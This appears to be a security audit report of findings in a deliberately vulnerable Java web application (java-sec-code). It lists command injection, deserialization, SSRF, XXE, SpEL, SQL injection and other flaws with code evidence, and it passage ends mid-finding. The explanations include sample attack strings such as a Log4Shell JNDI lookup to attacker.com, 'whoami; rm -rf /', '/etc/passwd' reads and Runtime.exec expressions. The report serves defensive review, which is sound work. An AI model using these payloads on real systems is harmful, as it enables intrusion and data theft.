
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Insecure RMI Server Configuration
- **File**: `src/main/java/org/joychou/RMI/Server.java:19`
- **CWE**: CWE-501
- **Evidence**:
```java
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
```
- **Explanation**: The RMI server is exported without enabling authentication or encryption. By default, Java RMI uses unencrypted sockets and does not verify the identity of the client. This allows any network user to connect to the RMI registry (port 1099) and invoke methods on the `Server` object. If the `Hello` interface or future implementations of this server contain methods that accept user input (e.g., for file operations, command execution, or data retrieval), an attacker can exploit this to perform unauthorized actions, read sensitive data, or potentially achieve Remote Code Execution (RCE) if the server processes untrusted input insecurely. Additionally, the lack of authentication means the service is exposed to denial-of-service attacks and unauthorized access.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: The `filepath` parameter is directly concatenated into a shell command string executed via `sh -c`. An attacker can supply a value like `; cat /etc/passwd` or `$(malicious_command)` to execute arbitrary system commands with the privileges of the application server.

### [CRITICAL] OS Command Injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
// ...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The `Host` header value is directly concatenated into a shell command. Since HTTP headers are fully controllable by the client, an attacker can inject shell metacharacters (e.g., `; cat /etc/passwd`) to achieve remote code execution.

### [HIGH] OS Command Injection via `filepath` parameter (Insufficient Sanitization)
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```java
String filterFilePath = SecurityUtil.cmdFilter(filepath);
// ...
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: Although a filter (`SecurityUtil.cmdFilter`) is applied, the result is still concatenated into a shell command string. Unless the filter is a strict allow-list that completely prevents shell metacharacters (which is rare and error-prone for "filters"), this remains vulnerable to command injection. Blacklist-based filters are generally bypassable. The safe approach is to avoid shell execution entirely or use strict allow-listing.

## src/main/java/org/joychou/controller/Cors.java

### [CRITICAL] Insecure CORS Configuration (Reflected Origin with Credentials)
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The application reflects the `Origin` header directly into the `Access-Control-Allow-Origin` response header while also setting `Access-Control-Allow-Credentials` to `true`. This allows any malicious website (e.g., `https://evil.com`) to make cross-origin requests to this endpoint and read the sensitive response data (including user PII like name and phone number) using the victim's authenticated session cookies. This is a classic Cross-Site Request Forgery (CSRF) / CORS misconfiguration vulnerability.

### [MEDIUM] Insecure CORS Configuration (Wildcard Origin)
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```java
response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: While `Access-Control-Allow-Origin: *` does not allow credentialed requests (cookies) by default, it allows any origin to read the response body. Since the endpoint returns sensitive user information (`info`), this exposes data to any website. Although less severe than the reflected origin case because cookies aren't sent, it still violates the principle of least privilege for API responses.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Insecure Deserialization of User Input
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```java
ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMeVul` endpoint takes a Base64-encoded cookie value, decodes it, and passes it directly to `ObjectInputStream.readObject()` without any validation or filtering of the deserialized classes. An attacker can craft a malicious serialized object (e.g., using ysoserial gadgets like CommonsCollections) to achieve Remote Code Execution (RCE) on the server.

### [CRITICAL] Insecure Deserialization via Jackson Polymorphic Typing
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```java
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
try {
    Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `Jackson` endpoint enables `enableDefaultTyping()` on an `ObjectMapper` and deserializes user-controlled input (`payload`) into `Object.class`. This allows an attacker to specify arbitrary class names in the JSON payload (e.g., `["org.jsecurity.realm.jndi.JndiRealmFactory", ...]`), leading to deserialization attacks such as JNDI injection or RCE, depending on the available gadget chains in the classpath.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Insecure Deserialization via Fastjson
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The application uses `com.alibaba.fastjson.JSON.parseObject` to deserialize user-controlled input (`params`) directly from the HTTP request body. Fastjson is notorious for its auto-type feature, which allows attackers to specify arbitrary Java classes via the `@type` field in the JSON payload. This can lead to Remote Code Execution (RCE) by instantiating malicious classes (e.g., `TemplatesImpl` as shown in the `main` method of the same file) that execute arbitrary code during deserialization. The presence of the `main` method with a known RCE payload confirms that the library version is vulnerable to this attack vector. An attacker can send a crafted JSON payload to the `/fastjson/deserialize` endpoint to execute arbitrary system commands on the server.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Path Traversal in File Upload
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The `singleFileUpload` method uses `file.getOriginalFilename()` directly in the file path without sanitization. An attacker can provide a filename containing path traversal sequences (e.g., `../../etc/cron.d/malicious` or `..\..\windows\system32\drivers\etc\hosts`) to write files to arbitrary locations on the server's filesystem. This can lead to Remote Code Execution (RCE) if the attacker can overwrite critical system files or place scripts in directories that are automatically executed (like cron jobs or web root).

### [CRITICAL] Path Traversal in File Upload
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The `uploadPicture` method also uses `multifile.getOriginalFilename()` directly in the file path. Although it performs some validation on the suffix and MIME type, it does not sanitize the filename against path traversal characters. An attacker can bypass the suffix check (e.g., by using a valid image suffix like `.jpg` but with a path traversal prefix like `../../var/www/html/shell.jpg`) to write a file to a web-accessible directory. If the server executes scripts from that directory or if the file is served with a content type that allows script execution (depending on server configuration), this can lead to RCE. Even if not directly executable, it allows overwriting arbitrary files.

### [HIGH] Insecure File Upload (Arbitrary File Write)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:50`
- **CWE**: CWE-434
- **Evidence**:
```java
@PostMapping("/upload")
public String singleFileUpload(@RequestParam("file") MultipartFile file,
                               RedirectAttributes redirectAttributes) {
    ...
    byte[] bytes = file.getBytes();
    Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
    Files.write(path, bytes);
    ...
}
```
- **Explanation**: The `/file/upload` endpoint allows uploading any file type without any validation of the file content, extension, or MIME type. This is a classic insecure file upload vulnerability. An attacker can upload a web shell (e.g., a JSP, PHP, or Python script) and, if the server is configured to execute scripts from the `/tmp/` directory (or if the file is moved to a web-accessible location by another process), gain remote code execution. Even if `/tmp/` is not web-accessible, the lack of validation makes this endpoint a high-risk vector for malicious file injection.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] Missing HttpOnly flag on JWT Cookie
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40`
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT cookie is set with `Secure` but lacks the `HttpOnly` flag. This allows client-side scripts (e.g., via Cross-Site Scripting) to read the authentication token via `document.cookie`. If an XSS vulnerability exists elsewhere in the application, an attacker can steal the JWT and impersonate the user.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell (JNDI Injection via Log4j)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-502
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The application accepts user input via the `token` parameter and passes it directly to `logger.error()`. If the underlying Log4j version is vulnerable (2.0-beta9 through 2.14.1, or 2.15.0 with specific configurations), this allows an attacker to trigger JNDI lookups by injecting strings like `${jndi:ldap://attacker.com/exploit}`. This leads to Remote Code Execution (RCE) as the server will attempt to connect to the attacker-controlled LDAP/RMI server and load malicious classes. The comment in the code explicitly references the Log4Shell exploit pattern, confirming the vulnerability context.

## src/main/java/org/joychou/controller/PathTraversal.java

### [CRITICAL] Path Traversal
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
    @GetMapping("/path_traversal/vul")
    public String getImage(String filepath) throws IOException {
        return getImgBase64(filepath);
    }
```
- **Explanation**: The `getImage` method accepts a `filepath` parameter directly from the user input without any validation or sanitization. This input is passed to `getImgBase64`, which uses it to construct a `File` object and read its contents. An attacker can supply a path like `../../etc/passwd` to read arbitrary files on the server's file system, leading to information disclosure.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via Unsafe Expression Evaluation
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
// ...
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `vuln1` endpoint accepts user-controlled input from the HTTP request body and passes it directly to `ExpressRunner.execute()` without any sanitization or security restrictions. The code comments explicitly demonstrate a payload that allows loading arbitrary classes from a remote URL (`java.net.URLClassLoader`) and instantiating them. This allows an attacker to execute arbitrary Java code on the server, leading to full system compromise.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` parameter is taken directly from the HTTP request and passed to `Runtime.getRuntime().exec()`. An attacker can supply arbitrary shell commands (e.g., `; cat /etc/passwd` or `$(whoami)` depending on how the OS parses the string, though `exec` with a single string on Unix often splits by whitespace, it still allows executing arbitrary binaries and arguments). This allows full remote code execution on the server.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: The `cmd` parameter is passed directly to `/bin/sh -c`. This is a classic shell injection vulnerability. An attacker can execute any arbitrary shell command on the host system by manipulating the `cmd` query parameter (e.g., `cmd=whoami; rm -rf /`). This results in complete system compromise.

### [CRITICAL] Remote Code Execution via Unsafe YAML Deserialization
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```java
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: The code uses SnakeYAML's default constructor, which allows arbitrary Java object instantiation. An attacker can provide a malicious YAML payload (e.g., using `!!javax.script.ScriptEngineManager`) to instantiate dangerous classes and execute arbitrary code on the server. This is a well-known critical vulnerability in SnakeYAML when `SafeConstructor` is not used.

### [CRITICAL] Remote Code Execution via Groovy Shell
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-94
- **Evidence**:
```java
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` parameter is passed directly to `GroovyShell.evaluate()`. Groovy is a dynamic language that can access the underlying Java runtime. An attacker can execute arbitrary Java code (e.g., `"open -a Calculator".execute()` or `Runtime.getRuntime().exec("id")`) by supplying malicious Groovy code in the `content` parameter. This allows full remote code execution.

### [HIGH] Remote Code Execution via JavaScript Engine
- **File**: `src/main/java/org/joychou/controller/Rce.java:100`
- **CWE**: CWE-94
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is used to load and execute a JavaScript file via the Nashorn engine. Since the URL is user-controlled, an attacker can point to a malicious JavaScript file hosted on their own server. The JavaScript engine in Java has access to Java classes, allowing the attacker to execute arbitrary Java code (e.g., `java.lang.Runtime.getRuntime().exec("id")`). This results in remote code execution.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via String Concatenation in JDBC
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
```
- **Explanation**: The `username` parameter is directly concatenated into the SQL query string without sanitization or parameterization. An attacker can supply a malicious `username` (e.g., `' OR '1'='1`) to bypass authentication, extract sensitive data (such as passwords, which are also returned in the response), or potentially execute destructive SQL commands depending on database permissions.

### [CRITICAL] SQL Injection via Improper Use of PreparedStatement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: Although `PreparedStatement` is used, the SQL string is constructed by concatenating user input before preparation. This renders the prepared statement ineffective against SQL injection because the malicious input is already part of the SQL structure. An attacker can inject arbitrary SQL logic to compromise the database.

### [HIGH] Sensitive Information Exposure in Response
- **File**: `src/main/java/org/joychou/controller/SQLI.java:72`
- **CWE**: CWE-200
- **Evidence**:
```java
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
```
- **Explanation**: The endpoint returns the user's password in the HTTP response body. Even if the password is hashed, exposing it (or the hash) to any user who can query the endpoint is a severe security flaw. Combined with the SQL injection vulnerabilities, this allows an attacker to dump the entire user table including credentials.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:45`
- **CWE**: CWE-918
- **Evidence**:
```java
    @RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
    public String URLConnectionVuln(String url) {
        return HttpUtils.URLConnection(url);
    }
```
- **Explanation**: The `url` parameter is taken directly from user input and passed to `HttpUtils.URLConnection` without any validation or sanitization. This allows an attacker to force the server to make requests to internal network resources (e.g., `http://169.254.169.254/latest/meta-data/` for cloud metadata, or `http://127.0.0.1:8080/admin` for internal services). The Javadoc explicitly mentions `file:///etc/passwd` as a potential vector, indicating that protocol restrictions are not enforced, allowing local file read as well.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:88`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpURLConnection/vuln")
    public String httpURLConnectionVuln(@RequestParam String url) {
        return HttpUtils.HttpURLConnection(url);
    }
```
- **Explanation**: Similar to the previous endpoint, the `url` parameter is used directly in an HTTP request without validation. This enables SSRF attacks against internal services and potentially local file access depending on the implementation of `HttpUtils.HttpURLConnection`.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:119`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/openStream")
    public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
        // ...
        URL u = new URL(url);
        // ...
        inputStream = u.openStream(); // send request
```
- **Explanation**: The `url` parameter is used to create a `java.net.URL` object and open a stream. This is a classic SSRF vulnerability. An attacker can use `file://` protocol to read local files (e.g., `/etc/passwd`) or `http://` to access internal network resources. The response is streamed back to the attacker, allowing data exfiltration.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:266`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpSyncClients/vuln")
    public String HttpSyncClients(@RequestParam("url") String url) {
        return HttpUtils.HttpAsyncClients(url);
    }
```
- **Explanation**: The `url` parameter is passed directly to an HTTP client without validation. This allows an attacker to initiate requests to internal hosts or services, leading to information disclosure or further attacks.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:278`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln1")
    public String RestTemplateUrlBanRedirects(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttpBanRedirects(url, headers);
    }
```
- **Explanation**: The `url` parameter is used in a REST template request without validation. Although redirects are banned, the initial request can still target internal IP addresses or services, enabling SSRF.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:286`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln2")
    public String RestTemplateUrl(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttp(url, headers);
    }
```
- **Explanation**: The `url` parameter is used in a REST template request without validation. This allows an attacker to make requests to internal resources, potentially following redirects to bypass any initial checks if they existed (though none are visible here).

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:299`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/hutool/vuln")
    public String hutoolHttp(String url){
        return HttpUtil.get(url);
    }
```
- **Explanation**: The `url` parameter is passed directly to Hutool's `HttpUtil.get` method without validation. This allows an attacker to perform SSRF attacks against internal network resources.

### [HIGH] Server-Side Request Forgery (SSRF) via DNS Rebinding
- **File**: `src/main/java/org/joychou/controller/SSRF.java:309`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/dnsrebind/vuln")
    public String DnsRebind(String url) {
        java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
        if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
            return "Dangerous url";
        }
        return HttpUtil.get(url);
    }
```
- **Explanation**: This endpoint attempts to mitigate SSRF by checking the URL, but it is vulnerable to DNS Rebinding attacks. The check `SecurityUtil.checkSSRFWithoutRedirect(url)` likely resolves the DNS name and checks the IP. However, the actual request `HttpUtil.get(url)` may resolve the DNS name again. If the DNS record has a very short TTL (or is manipulated), the second resolution could return an internal IP address, bypassing the initial check. Setting `networkaddress.cache.negative.ttl` to 0 does not prevent positive DNS caching or rebinding.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) via Apache Velocity
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```java
StringWriter swOut = new StringWriter();
Velocity.evaluate(context, swOut, "test", template);
```
- **Explanation**: The `template` parameter is taken directly from the user input (`@GetMapping("/velocity") public void velocity(String template)`) and passed to `Velocity.evaluate`. Apache Velocity allows arbitrary code execution through its template syntax (e.g., accessing `Runtime.getRuntime().exec()`). An attacker can supply a malicious template string to execute arbitrary system commands on the server, leading to full compromise of the application host.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Injection via Unrestricted Expression Evaluation
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-94
- **Evidence**:
```java
    @RequestMapping("/spel/vuln1")
    public String spel_vuln1(String value) {
        ExpressionParser parser = new SpelExpressionParser();
        return parser.parseExpression(value).getValue().toString();
    }
```
- **Explanation**: The `value` parameter is directly passed to `SpelExpressionParser.parseExpression()` without any sanitization or restriction. By default, `SpelExpressionParser` uses a `StandardEvaluationContext` which allows access to the Java runtime. An attacker can supply a payload like `T(java.lang.Runtime).getRuntime().exec('malicious_command')` to achieve Remote Code Execution (RCE) on the server.

### [CRITICAL] SpEL Injection via StandardEvaluationContext
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-94
- **Evidence**:
```java
    @RequestMapping("spel/vuln2")
    public String spel_vuln2(String value) {
        StandardEvaluationContext context = new StandardEvaluationContext();
        SpelExpressionParser parser = new SpelExpressionParser();
        Expression expression = parser.parseExpression(value, new TemplateParserContext());
        Object x = expression.getValue(context);    // trigger vulnerability point
        return x.toString();   // response
    }
```
- **Explanation**: The `value` parameter is parsed using `TemplateParserContext` and evaluated against a `StandardEvaluationContext`. This context provides full access to Java classes and methods. An attacker can exploit this by sending a payload wrapped in `#{...}` (e.g., `#{T(java.lang.Runtime).getRuntime().exec('malicious_command')}`) to execute arbitrary system commands, leading to full compromise of the application server.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` parameter is directly concatenated into the redirect response without validation. An attacker can craft a URL like `http://victim.com/urlRedirect/redirect?url=http://malicious.com` to trick users into visiting a malicious site, which can be used for phishing or credential theft.

### [HIGH] Open Redirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `url` parameter is directly set as the `Location` header for a 301 redirect without any validation. This allows an attacker to redirect users to arbitrary external URLs, facilitating phishing attacks.

### [HIGH] Open Redirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: The `url` parameter is passed directly to `response.sendRedirect()` without validation. This enables an open redirect vulnerability where an attacker can redirect users to malicious sites.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `src/main/java/org/joychou/controller/XSS.java:30`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `reflect` method takes a user-supplied parameter `xss` and returns it directly in the HTTP response body without any sanitization or encoding. Since the method is annotated with `@ResponseBody`, Spring MVC will write this string directly to the response. If the `Content-Type` is `text/html` (which is often the default or can be influenced by the client's `Accept` header in some configurations, or if the browser sniffs the content type), an attacker can inject malicious JavaScript (e.g., `<script>alert(1)</script>`) which will execute in the victim's browser when they visit the crafted URL. This allows for session hijacking, credential theft, or other client-side attacks.

### [HIGH] Stored Cross-Site Scripting (XSS) via Cookie
- **File**: `src/main/java/org/joychou/controller/XSS.java:58`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/stored/show")
    @ResponseBody
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
- **Explanation**: The `show` method retrieves the value of the `xss` cookie and returns it directly in the response body without sanitization. An attacker can first set a malicious payload in the `xss` cookie using the `/xss/stored/store` endpoint (or by manipulating the cookie directly if they have access). When a victim visits the `/xss/stored/show` endpoint, the malicious script stored in the cookie is reflected in the response. If the response is interpreted as HTML by the browser, the script will execute. This is a form of stored XSS because the payload persists in the cookie and is executed when the data is retrieved and rendered.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure Deserialization via XStream
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:29`
- **CWE**: CWE-502
- **Evidence**:
```java
String xml = WebUtils.getRequestBody(request);
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The application deserializes user-controlled XML input using XStream with `AnyTypePermission.ANY`. This configuration disables all security restrictions, allowing an attacker to craft a malicious XML payload that instantiates arbitrary classes and executes remote code (RCE) on the server. This is a critical vulnerability as it leads to full system compromise.

## src/main/java/org/joychou/controller/XXE.java

### [CRITICAL] XML External Entity (XXE) Injection in XMLReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The `XMLReader` is created without disabling external entity resolution or doctype declarations. An attacker can send a malicious XML payload containing an external entity (e.g., `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`) to read local files, perform SSRF, or cause Denial of Service.

### [CRITICAL] XML External Entity (XXE) Injection in JDOM2 SAXBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: The `SAXBuilder` is instantiated without setting features to disable external entities. This allows an attacker to exploit XXE vulnerabilities to read sensitive files or access internal network resources.

### [CRITICAL] XML External Entity (XXE) Injection in DOM4J SAXReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: The `SAXReader` is used without configuring it to disallow doctype declarations or external entities. This exposes the application to XXE attacks, allowing unauthorized file disclosure or SSRF.

### [CRITICAL] XML External Entity (XXE) Injection in SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The `SAXParserFactory` is not configured to disable external general and parameter entities. An attacker can craft an XML payload to trigger XXE, leading to information disclosure or remote code execution in some contexts.

### [CRITICAL] XML External Entity (XXE) Injection in Commons Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: The `Digester` is used without setting features to prevent external entity resolution. This allows an attacker to exploit XXE vulnerabilities to read local files or perform SSRF.

### [CRITICAL] XML External Entity (XXE) Injection in DocumentBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The `DocumentBuilderFactory` is not configured to disable external entities or doctype declarations. This allows an attacker to send a malicious XML payload to read local files or access internal network resources.

### [CRITICAL] XML External Entity (XXE) Injection in DocumentBuilder with XInclude
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The `DocumentBuilderFactory` is configured to be XInclude aware but does not disable external entities or doctype declarations. This allows an attacker to exploit XXE vulnerabilities, potentially leading to file disclosure or SSRF.

### [CRITICAL] XML External Entity (XXE) Injection in XMLReader via SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `SAXParserFactory` is not configured to disable external entities. This allows an attacker to exploit XXE vulnerabilities to read local files or perform SSRF.

### [CRITICAL] XML External Entity (XXE) Injection in DocumentHelper
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: The `DocumentHelper.parseText` method is used without ensuring that the underlying parser is configured to disable external entities. This allows an attacker to exploit XXE vulnerabilities, leading to information disclosure or SSRF.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [CRITICAL] XML External Entity (XXE) Injection via Apache POI
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
